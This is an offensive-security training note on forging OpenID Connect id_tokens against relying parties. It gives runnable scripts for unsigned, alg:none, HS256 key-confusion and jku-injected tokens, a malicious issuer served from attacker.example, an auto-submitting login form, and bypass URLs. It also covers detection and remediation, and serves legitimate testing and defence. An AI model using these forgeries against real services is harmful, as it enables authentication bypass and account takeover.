# OIDC ID Token Attacks

An OpenID Connect `id_token` is the entire identity assertion a relying party receives, so a relying party that accepts one without verifying its signature, issuer, audience or nonce can be logged into as anybody by anybody.

> [!warning] Authorized use only
> Forging an identity assertion is authentication bypass, not a configuration observation. Run these techniques only against systems you own or hold explicit written authorization to test. Mint forged tokens with keys you generated yourself, never with material recovered from the target, and take care that a self-hosted "malicious issuer" is reachable only from your own test browser — an attacker-controlled `jwks_uri` left registered on a live relying party is a permanent backdoor.

---

## Overview

OAuth 2.0 authorizes; OpenID Connect authenticates. The difference is one artefact: a JWT called the `id_token`, defined in OpenID Connect Core 1.0 §2, asserting `iss`, `sub`, `aud`, `exp`, `iat` and — when requested — `nonce`. The relying party (RP) turns that JWT into a local session, so every check the RP skips is an authentication bypass. One clause of the spec's validation rules is the hinge of this whole note:

> If the ID Token is received via direct communication between the Client and the Token Endpoint (which it is in this flow), the TLS server validation MAY be used to validate the issuer in place of checking the token signature. The Client MUST validate the signature of all other ID Tokens according to JWS.

In other words: a *back-channel* `id_token`, fetched by the RP's server over TLS from the token endpoint, is trustworthy because of the transport. A **front-channel** `id_token` — one that arrives in a fragment, a `form_post` body, or a `postMessage`, having passed through the victim's browser — has no such protection and its signature MUST be verified. Browser-delivered OIDC is therefore exactly where the failures cluster: SPAs and hybrid flows that read the token out of `location.hash`, mobile web-views, and "log in with your company domain" multi-tenant RPs.

This note is the RP-side, browser-flow angle. The identity-layer reference — ID token structure, discovery, JWKS handling, the UserInfo endpoint — is owned by OpenID Connect in the API course, and generic JWT signature attacks are developed in depth in [[JSON-Web-Tokens(JWT)]]. Neither is restated here; what follows is what changes when the token comes through a browser.

---

## How It Works

### Where the token reaches the browser

| Response type | Delivery | Signature verification |
|---|---|---|
| `code` | Back channel, RP server ↔ token endpoint | MAY rely on TLS (§3.1.3.7) |
| `id_token` | Front channel, fragment or `form_post` | **MUST** verify (§3.2.2.11) |
| `id_token token` | Front channel | **MUST** verify, plus `at_hash` |
| `code id_token` (hybrid) | Front channel `id_token` + back-channel exchange | **MUST** verify the front-channel one (§3.3.2.12) |
| `web_message` renewal | `postMessage` from a hidden iframe | **MUST** verify |

An SPA that "uses the code flow" but *also* consumes an `id_token` from the hybrid response, or from silent renewal, is in the MUST column whether its developers realise it or not.

### The six RP-side checks

OIDC Core §3.1.3.7 (mirrored for the implicit and hybrid flows in §3.2.2.11 and §3.3.2.12) requires the RP to verify the **JWS signature** with a key from the issuer, that **`iss`** exactly matches the discovered Issuer Identifier, that **`aud`** contains this RP's `client_id` and no untrusted extra audience, that **`exp`** is in the future and **`iat`** recent, and — where one was sent — that **`nonce`** equals this session's value (§3.1.2.1, §15.5.2). A sixth check is the RP's own: identity must be keyed on **`(iss, sub)`** (§5.7), with `email` treated as a display attribute. Each of the nine attacks below is one of these checks going missing.

### Why `(iss, sub)` and not `email`

OpenID Connect Core 1.0 §5.7 is unusually direct:

> The `sub` (subject) and `iss` (issuer) Claims from the ID Token, used together, are the only Claims that an RP can rely upon as a stable identifier for the End-User … an Issuer MAY re-use an `email` Claim Value across different End-Users at different points in time.

And §5.1 defines `email_verified` as true only when "the OP took affirmative steps to ensure that this e-mail address was controlled by the End-User". An RP that keys on `email` and ignores `email_verified` is trusting an attribute the spec explicitly refuses to guarantee.

---

## Finding It

### 1. Capture the token where the browser sees it

```bash
# Straight out of a captured fragment or form_post body
ID_TOKEN='eyJhbGciOiJSUzI1NiIsImtpZCI6InJzMSIsInR5cCI6IkpXVCJ9.eyJpc3M...'

hdr() { echo "$1" | cut -d. -f1 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool; }
pld() { echo "$1" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -m json.tool; }

hdr "$ID_TOKEN"   # alg, kid, and any jku / jwk / x5u / x5c
pld "$ID_TOKEN"   # iss, aud, sub, nonce, exp, email, email_verified
```

Note whether the header carries `jku`, `jwk`, `x5u` or a path-shaped `kid` — each is a key-source parameter the RP may be foolish enough to follow.

### 2. Map the RP's verification behaviour

Six mutations, each isolating one check — corrupt the signature segment (is it checked at all?), set `"alg":"none"` with an empty signature (algorithm allow-list), re-sign `HS256` with the IdP's public key (key confusion), change `aud` to another client of the same IdP (audience check), change `iss` to an attacker-hosted issuer (issuer pinning), and delete or alter `nonce` (replay binding). Replay each into the callback and record whether a session is established. The first is the cheapest and the most decisive — if a corrupted signature is accepted, nothing else matters:

```bash
# Corrupt only the signature segment, leaving header and payload intact
python3 - "$ID_TOKEN" <<'PY'
import sys
h,p,s = sys.argv[1].split('.')
print(f"{h}.{p}.{s[:-4] + ('AAAA' if s[-4:] != 'AAAA' else 'BBBB')}")
PY
```

### 3. Read the discovery document and the JWKS

```bash
DISC=$(curl -s https://idp.example.com/.well-known/openid-configuration)
echo "$DISC" | python3 -c 'import json,sys;d=json.load(sys.stdin);print(json.dumps({k:d.get(k)
  for k in ("issuer","jwks_uri","id_token_signing_alg_values_supported")},indent=2))'
curl -s "$(echo "$DISC" | python3 -c 'import json,sys;print(json.load(sys.stdin)["jwks_uri"])')" \
  | python3 -m json.tool
```

If `id_token_signing_alg_values_supported` includes `HS256` alongside `RS256`, the RP may accept either — the precondition for key confusion.

### 4. Look for an attacker-supplied issuer

The highest-severity variant. Any RP that lets a user, tenant admin or URL parameter choose *which* issuer to trust is handing over the signing key:

```bash
# Multi-tenant "enter your company domain" SSO, and tenant-configurable OIDC
curl -sS https://client.example/static/app.js \
  | grep -nE 'openid-configuration|jwks_uri|issuer|discoveryUrl|authority' | head -30

# Endpoints that take an issuer/domain and go fetch it
curl -sSi 'https://client.example/api/sso/discover?domain=idp.attacker.example' | head -20
```

An RP that fetches `https://<user-supplied>/.well-known/openid-configuration` is both an SSRF sink ([[Server-Side-Request-Forgery]]) and a complete authentication bypass.

### 5. Check the claim-trust logic

Re-read the payload from step 1 for `sub`, `email`, `email_verified` and `preferred_username`, then create a second IdP account whose email differs from the first and see which claim the RP actually keys the local account on.

---

## Exploitation

### Setting up a forging environment

Everything below is reproducible locally with a key pair you control:

```bash
mkdir -p /tmp/oidc-forge && cd /tmp/oidc-forge
openssl genrsa -out evil.key 2048
openssl rsa -in evil.key -pubout -out evil.pub
python3 -m pip install --user 'pyjwt[crypto]'    # commands below verified on PyJWT 2.12.1
```

### Attack 1 — unverified signature

The RP base64-decodes the payload and trusts it. Common in SPAs that call a client-side decode helper and never hand the token to a verifying library. Change the payload, keep any signature, resubmit:

```bash
python3 - <<'PY'
import base64, json
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
hdr = {"alg":"RS256","kid":"rs1","typ":"JWT"}
pld = {"iss":"https://idp.example.com","sub":"admin-0001","aud":"client-id-123",
       "nonce":"n-9f2c","email":"admin@corp.example","email_verified":True,
       "exp":4102444800,"iat":1700000000}
tok = f"{b64u(json.dumps(hdr,separators=(',',':')).encode())}." \
      f"{b64u(json.dumps(pld,separators=(',',':')).encode())}." \
      "AAAAinvalidsignatureAAAA"
print(tok)
PY
```

Deliver it exactly as the IdP would. For a `form_post` RP that is an auto-submitting page:

```html
<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8"><meta name="referrer" content="no-referrer">
<title>Signing in&hellip;</title></head>
<body onload="document.forms[0].submit()">
  <!-- Identical in shape to the POST the real IdP sends
       (OAuth 2.0 Form Post Response Mode). -->
  <form method="POST" action="https://client.example/oidc/callback">
    <input type="hidden" name="id_token" value="eyJhbGciOiJSUzI1NiIsImtpZCI6InJzMSIsInR5cCI6IkpXVCJ9.eyJpc3MiOi...AAAAinvalidsignatureAAAA">
    <input type="hidden" name="state"    value="s-4d1a">
    <noscript><button type="submit">Continue</button></noscript>
  </form>
</body>
</html>
```

For a fragment-mode SPA a plain navigation is enough — `location.replace("https://client.example/callback#id_token=" + t + "&token_type=Bearer&state=s-4d1a")` from any attacker page. A vulnerable RP answers either delivery with a session:

```http
HTTP/1.1 302 Found
Location: https://client.example/dashboard
Set-Cookie: session=3fa1...; Path=/; HttpOnly; Secure; SameSite=Lax
```

### Attack 2 — `alg: none`

RFC 7519 permits the `none` algorithm; RFC 8725 (BCP 225) §3.1 tells implementers to reject it and to use an explicit algorithm allow-list. Libraries that pick the algorithm from the token header rather than from configuration accept it.

```bash
python3 - <<'PY'
import base64, json
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
h = b64u(json.dumps({"alg":"none","typ":"JWT"},separators=(',',':')).encode())
p = b64u(json.dumps({"iss":"https://idp.example.com","sub":"admin-0001",
                     "aud":"client-id-123","nonce":"n-9f2c","exp":4102444800},
                    separators=(',',':')).encode())
print(f"{h}.{p}.")          # note the trailing dot: empty signature segment
PY
```

```text
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpc3MiOiJodHRwczovL2lkcC5leGFtcGxlLmNvbSIsInN1YiI6ImFkbWluLTAwMDEiLCJhdWQiOiJjbGllbnQtaWQtMTIzIiwibm9uY2UiOiJuLTlmMmMiLCJleHAiOjQxMDI0NDQ4MDB9.
```

Try `None`, `NONE` and `nOnE` too — case-sensitive allow-lists have been bypassed by case alone.

### Attack 3 — RS256 → HS256 key confusion

The IdP's *public* key is public. If the RP calls a verify function that selects HMAC because the header says `HS256`, and passes the configured RSA public key as the shared secret, the attacker can sign. Note that a well-behaved library refuses to help — PyJWT 2.12.1 raises `InvalidKeyError: The specified key is an asymmetric key or x509 certificate and should not be used as an HMAC secret` — so the forge is done by hand:

First convert the IdP's published JWK to the PEM form an RP would have configured, then sign with those exact bytes:

```bash
python3 - <<'PY'
import json, base64
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
from cryptography.hazmat.primitives import serialization
k = json.load(open('jwks.json'))['keys'][0]           # saved from the jwks_uri above
d = lambda s: int.from_bytes(base64.urlsafe_b64decode(s + '=' * (-len(s) % 4)), 'big')
open('idp_pub.pem','wb').write(
    RSAPublicNumbers(d(k['e']), d(k['n'])).public_key().public_bytes(
        serialization.Encoding.PEM,
        serialization.PublicFormat.SubjectPublicKeyInfo))
PY
```

```bash
python3 - <<'PY'
import base64, json, hmac, hashlib
# The secret is the byte-for-byte PEM the RP holds — trailing newline included
# or excluded. Try both; they produce different signatures.
pem = open('idp_pub.pem','rb').read()
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=')
h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(',',':')).encode())
p = b64u(json.dumps({"iss":"https://idp.example.com","sub":"admin-0001",
                     "aud":"client-id-123","nonce":"n-9f2c","exp":4102444800},
                    separators=(',',':')).encode())
for key in (pem, pem.rstrip(b'\n')):
    sig = b64u(hmac.new(key, h + b'.' + p, hashlib.sha256).digest())
    print((h + b'.' + p + b'.' + sig).decode())
PY
```

Beware a genuine spec subtlety here: OIDC Core §3.1.3.7 states that when the `alg` is MAC-based, "the octets of the UTF-8 representation of the `client_secret` … are used as the key". So `HS256` is legitimate in OIDC — with the *client secret*, which is not public. The vulnerability is an RP that reaches for the public key instead.

### Attack 4 — `jku` / `jwk` / `x5u` header injection

If the RP resolves the verification key from the token header instead of a pinned JWKS, it verifies against a key you chose. Mint the token and serve the matching JWKS:

```bash
python3 - <<'PY'
import json, base64, jwt
from cryptography.hazmat.primitives import serialization

priv = open('/tmp/oidc-forge/evil.key','rb').read()
tok = jwt.encode(
    {"iss":"https://idp.example.com","sub":"admin-0001","aud":"client-id-123",
     "nonce":"n-9f2c","email":"admin@corp.example","email_verified":True,
     "exp":4102444800},
    priv, algorithm="RS256",
    headers={"kid":"evil-1", "jku":"https://attacker.example/jwks.json"})
print(tok)

# Publish the matching public key so the RP's fetch succeeds
pub = serialization.load_pem_public_key(open('/tmp/oidc-forge/evil.pub','rb').read())
n = pub.public_numbers()
b64u = lambda i: base64.urlsafe_b64encode(
    i.to_bytes((i.bit_length() + 7) // 8, 'big')).rstrip(b'=').decode()
json.dump({"keys":[{"kty":"RSA","use":"sig","alg":"RS256","kid":"evil-1",
                    "n": b64u(n.n), "e": b64u(n.e)}]},
          open('/tmp/oidc-forge/jwks.json','w'))
print(open('/tmp/oidc-forge/jwks.json').read())
PY
```

```bash
cd /tmp/oidc-forge && python3 -m http.server 8000 --bind 0.0.0.0
# front with TLS on attacker.example so https://attacker.example/jwks.json resolves
```

The RP fetches `https://attacker.example/jwks.json`, finds `kid: evil-1`, verifies successfully against your key, and issues a session for `admin-0001`. `jwk` embeds the key inline (no fetch needed), `x5u` points at a PEM certificate chain, and `x5c` embeds one — all four are the same bug. [[JWT-Authentication-Bypass-via-jku-Header-Injection]] and [[JWT-Authentication-Bypass-via-JWK-Header-Injection]] carry the full mechanics; [[JWT-Authentication-Bypass-via-kid-Header-Path-Traversal]] covers the `kid` variant, where a path-shaped `kid` selects a file whose contents you already know (`/dev/null` gives an empty key).

Bypasses when the RP allow-lists the `jku` host: try `https://idp.example.com@attacker.example/jwks.json`, `https://idp.example.com.attacker.example/jwks.json`, and an open redirect on the IdP's own origin — the same matcher failures catalogued in [[OAuth-Redirect-URI-Attacks]].

### Attack 5 — attacker-controlled `jwks_uri` through discovery

The most complete version of Attack 4, and the one that needs no header parameter at all. It applies to any RP that discovers its issuer at runtime — multi-tenant SaaS with "connect your own OIDC provider", or a login page that takes a company domain.

Stand up a full issuer:

```bash
mkdir -p /tmp/evil-idp/.well-known && cd /tmp/evil-idp
cat > .well-known/openid-configuration <<'JSON'
{
  "issuer": "https://idp.attacker.example",
  "authorization_endpoint": "https://idp.attacker.example/authorize",
  "token_endpoint": "https://idp.attacker.example/token",
  "jwks_uri": "https://idp.attacker.example/jwks.json",
  "response_types_supported": ["code", "id_token", "id_token token"],
  "subject_types_supported": ["public"],
  "id_token_signing_alg_values_supported": ["RS256"]
}
JSON
cp /tmp/oidc-forge/jwks.json ./jwks.json
python3 -m http.server 8000 --bind 0.0.0.0
```

Register it with the target and log in. Two things then decide the impact:

- If the RP keys identity on `(iss, sub)`, you control an identity in *your own* tenant only — correct behaviour, low severity.
- If the RP keys on `email` (or on `sub` alone), assert `"email":"victim@corp.example"` with `"email_verified":true` and you are the victim, cross-tenant. That is a critical authentication bypass, and it is common enough that it is worth testing on every multi-tenant OIDC integration you meet.

```json
{
  "iss": "https://idp.attacker.example",
  "sub": "attacker-controlled-id",
  "aud": "client-id-123",
  "email": "victim@corp.example",
  "email_verified": true,
  "nonce": "n-9f2c",
  "exp": 4102444800
}
```

### Attack 6 — missing `aud`: cross-client replay on a shared IdP

Multi-tenant IdPs issue tokens signed by the same key to thousands of relying parties. If the target RP verifies the signature and `iss` but not `aud`, register your own application at that IdP, log in to it with your own account, and replay the resulting `id_token` at the target.

```http
POST /oidc/callback HTTP/1.1
Host: client.example
Content-Type: application/x-www-form-urlencoded

id_token=eyJhbGciOiJSUzI1NiIsImtpZCI6InJzMSJ9.eyJpc3MiOiJodHRwczovL2lkcC5leGFtcGxlLmNvbSIsImF1ZCI6ImF0dGFja2Vycy1vd24tY2xpZW50IiwibnVi...&state=s-4d1a
```

The signature is genuine, the issuer is genuine, and `aud` names the attacker's client — which the RP never looked at. OIDC Core §3.1.3.7 requires rejection both when the RP is absent from `aud` **and** when `aud` "contains additional audiences not trusted by the Client".

A related check: `azp` (authorized party). Where present it names the party the token was issued to, and §3.1.3.7 says the client SHOULD verify its own `client_id` is that value.

### Attack 7 — missing `iss`: issuer substitution

If the RP verifies the signature against whatever key discovery produced but never pins `iss` to the issuer it discovered, a token from any issuer the RP can be pointed at is accepted. On a multi-tenant IdP endpoint serving several tenants under one path, the practical form is a token minted in the attacker's tenant and replayed into the victim's.

### Attack 8 — missing or reused `nonce`

`nonce` is what stops a captured token being replayed into a different login attempt. OIDC Core §3.1.3.7 requires that if a `nonce` was sent, a matching `nonce` claim MUST be present and equal; §15.5.2 adds that "sufficient entropy MUST be present in the nonce values used to prevent attackers from guessing values". Test three things:

1. Replay a previously captured, still-unexpired `id_token` into a fresh login — accepted means no nonce binding.
2. Delete the `nonce` claim and re-sign — accepted means the check is conditional on presence rather than on what was sent.
3. Run two flows in parallel and swap their tokens — accepted means the nonce is checked for validity but not against *this* session.

This is the identity-layer twin of the `state` failure in [[OAuth-State-CSRF-and-Account-Linking]], and RFC 9700 §4.7.1 treats a correctly-validated `nonce` as an acceptable CSRF countermeasure — which means a missing one removes that protection as well as enabling replay.

### Attack 9 — trusting the wrong claim

No signature work at all. Log in legitimately with an attacker-owned IdP account whose profile asserts the victim's email address, and let the RP merge you in:

```json
{
  "iss": "https://idp.example.com",
  "sub": "attacker-9931",
  "aud": "client-id-123",
  "email": "victim@corp.example",
  "email_verified": false,
  "preferred_username": "victim",
  "exp": 4102444800
}
```

Against §5.7 this is entirely legitimate token content — the bug is the RP treating `email` as an identifier. Watch also for RPs that read `preferred_username`, `name` or a custom `groups`/`roles` claim for authorization decisions; anything the IdP lets a user set is attacker-controlled input.

---

## Impact

| Outcome | Precondition | Severity |
|---|---|---|
| Authentication bypass as any user | Signature unverified, `alg:none`, or key confusion | Critical — arbitrary identity, no credentials needed |
| Authentication bypass via attacker-controlled key source | RP follows `jku`/`jwk`/`x5u`/`kid` or a runtime `jwks_uri` | Critical — silent, repeatable, survives password changes |
| Cross-tenant takeover on a multi-tenant RP | Attacker registers an issuer; RP keys identity on `email` | Critical — one malicious tenant compromises every other |
| Cross-client replay on a shared IdP | `aud`/`azp` unchecked | High — attacker needs only their own app at the same IdP |
| Token replay into another login session | `nonce` missing or unbound | High — combines with any leakage vector |
| Privilege escalation inside the RP | RP reads `groups`/`roles` from the `id_token` | High — admin access without touching authentication |
| Account merge via unverified email | `email_verified` ignored, `email` used as key | Critical — no forgery required at all |
| SSRF into internal networks | RP fetches a user-supplied discovery or `jwks_uri` | Medium–High — see the SSRF note |

---

## Detection

- **Log every `id_token` validation failure at the RP** with the failing check named — signature, `iss`, `aud`, `exp`, `nonce`. A sudden spread of *different* failure reasons from one source is the mutation matrix in *Finding It* being run against you, and it is unmistakable.
- **Alert on any `alg` outside your configured allow-list** (including `none` in any casing) and on the presence of `jku`, `jwk`, `x5u` or `x5c` in an inbound header. A conforming IdP identifies its key with `kid` alone; there is no benign source for the rest.
- **Alert on outbound fetches from the RP to a JWKS or discovery URL not on the pinned list.** This is the clearest signal for Attacks 4 and 5, and it fires at the moment of exploitation rather than afterwards.
- **Alert on an `id_token` whose `iss` is not the pinned issuer, or whose `aud`/`azp` is not this client** — the single query that catches Attacks 6 and 7.
- **Alert on a `nonce` that matches no outstanding authentication request** for the presenting session, and on any `nonce` seen twice.
- **Log identity resolution, not just authentication** — record the `(iss, sub)` each session resolved to alongside the email displayed; an account whose pair changes, or which suddenly resolves from a new issuer, is an account under attack. At the IdP, alert equally on tenant-supplied `jwks_uri` values pointing outside the tenant's own domains.

---

## Remediation

- **Verify the signature of every front-channel `id_token`.** OIDC Core §3.1.3.7 permits leaning on TLS only for tokens fetched by the RP directly from the token endpoint; anything that passed through a browser MUST be verified as JWS. Use a maintained OIDC-certified library and never a hand-rolled decode.
- **Pin the algorithm.** Configure an explicit allow-list — normally `RS256` alone, or whatever was set as `id_token_signed_response_alg` at registration — and reject everything else including `none`. RFC 8725 (BCP 225) §3.1 and §3.2 make this and "use algorithm-appropriate key types" explicit.
- **Pin the key source.** Resolve keys only from the `jwks_uri` in the discovery document of the *pinned* issuer, over TLS, with a bounded cache and a rate-limited refresh on unknown `kid`. **Ignore `jku`, `jwk`, `x5u` and `x5c` entirely**, and treat `kid` as an opaque lookup key with no filesystem or URL semantics.
- **Never take an issuer, discovery URL or `jwks_uri` from user input.** For multi-tenant OIDC, require an administrative registration workflow with domain-ownership proof, store the issuer server-side against the tenant, and resolve it from the tenant record rather than from the request.
- **Validate `iss` by exact string comparison** against the discovered Issuer Identifier and **`aud`** against this client's `client_id`, rejecting any additional untrusted audience; verify `azp` when present. **Enforce `exp` and bound `iat`** with a small clock skew — OIDC Core §3.1.3.7 notes `iat` "can be used to reject tokens that were issued too far away from the current time, limiting the amount of time that nonces need to be stored".
- **Send a high-entropy `nonce` on every authentication request**, store it against the browser session, require it in the `id_token`, compare it, and consume it on first use (§3.1.2.1, §15.5.2).
- **Key user identity on `(iss, sub)`**, per §5.7, and store that pair as the account's federation key. Treat `email`, `preferred_username` and `name` as display attributes.
- **If email must ever be used to match**, require `email_verified: true`, require the issuer to be one you trust to have verified it, and confirm out of band before merging into an existing account.
- **Do not read authorization decisions from `id_token` claims** the IdP lets end users set; map `(iss, sub)` to roles held in your own store.
- **Prefer the authorization code flow with PKCE and a back-channel exchange** over hybrid or `id_token` response types — the *OAuth 2.0 for Browser-Based Applications* draft (IETF OAuth WG, Best Current Practice, in the RFC Editor queue at time of writing) is the current guidance — and scrub the token from the URL and from web storage as soon as the session cookie exists, per [[OAuth-Token-Leakage]].

---

## References

- OpenID Connect Core 1.0 incorporating errata set 2, OpenID Foundation (December 2023) — §2 (ID Token), §3.1.2.1 (Authentication Request, `nonce`), §3.1.3.7 (ID Token Validation), §3.2.2.11 (implicit-flow ID Token Validation), §3.3.2.12 (hybrid-flow validation), §5.1 (Standard Claims, `email_verified`), §5.7 (Claim Stability and Uniqueness), §15.5.2 (Nonce Implementation Notes). <https://openid.net/specs/openid-connect-core-1_0.html>
- OpenID Connect Discovery 1.0, OpenID Foundation — Issuer Identifier, `/.well-known/openid-configuration`, `jwks_uri`. <https://openid.net/specs/openid-connect-discovery-1_0.html>
- RFC 7519 (JWT), RFC 7515 §4.1 (JWS `jku`, `jwk`, `x5u`, `x5c`, `kid` header parameters), RFC 7517 (JWK).
- RFC 8725 (BCP 225) — *JSON Web Token Best Current Practices*, §3.1 (verify the algorithm), §3.2 (use appropriate algorithms), §3.8 (validate all claims). <https://www.rfc-editor.org/rfc/rfc8725>
- RFC 9700 (BCP 240, January 2025) — *Best Current Practice for OAuth 2.0 Security*, §4.7.1 (`nonce` as a CSRF countermeasure). <https://www.rfc-editor.org/rfc/rfc9700>
- OAuth 2.0 Form Post Response Mode, OpenID Foundation. <https://openid.net/specs/oauth-v2-form-post-response-mode-1_0.html>
- *OAuth 2.0 for Browser-Based Applications* — IETF OAuth WG Internet-Draft, intended status Best Current Practice, not yet an RFC at time of writing. <https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/>
- PyJWT documentation — algorithm selection and the asymmetric-key-as-HMAC-secret guard; behaviour above verified against PyJWT 2.12.1. <https://pyjwt.readthedocs.io/>

---

## Related

- [[OAuth-SAML-and-SSO-Attacks]] — the module hub covering OAuth, OIDC and SAML browser attacks together.
- [[JSON-Web-Tokens(JWT)]] — the generic JWT attack surface this note applies to the identity assertion.
- [[JWT-Authentication-Bypass-via-Unverified-Signature]] — the base case, worked as a lab.
- [[JWT-Authentication-Bypass-via-Flawed-Signature-Verification]] — accepting a signature that was never checked.
- [[JWT-Authentication-Bypass-via-jku-Header-Injection]] — full mechanics of attacker-hosted JWKS.
- [[JWT-Authentication-Bypass-via-JWK-Header-Injection]] — the embedded-key variant.
- [[JWT-Authentication-Bypass-via-kid-Header-Path-Traversal]] — `kid` treated as a filesystem path.
- [[jwt_tool]] — automating the mutation matrix in *Finding It*.
- [[OAuth-Redirect-URI-Attacks]] — the same host-matching bypasses reused against a `jku` allow-list.
- [[OAuth-State-CSRF-and-Account-Linking]] — `nonce` and `state` are the same binding problem at two layers.
- [[OAuth-Token-Leakage]] — how a signed, valid `id_token` reaches an attacker in the first place.
- [[Server-Side-Request-Forgery]] — a user-supplied discovery or `jwks_uri` is also an outbound-fetch sink.
- [[SSO-Testing-Tooling]] — Burp setup for capturing and replaying `id_token` values.
- OpenID Connect — the identity-layer reference, owned by the API course.
- JWT in API Context — the same token validated at an API rather than in a browser flow.
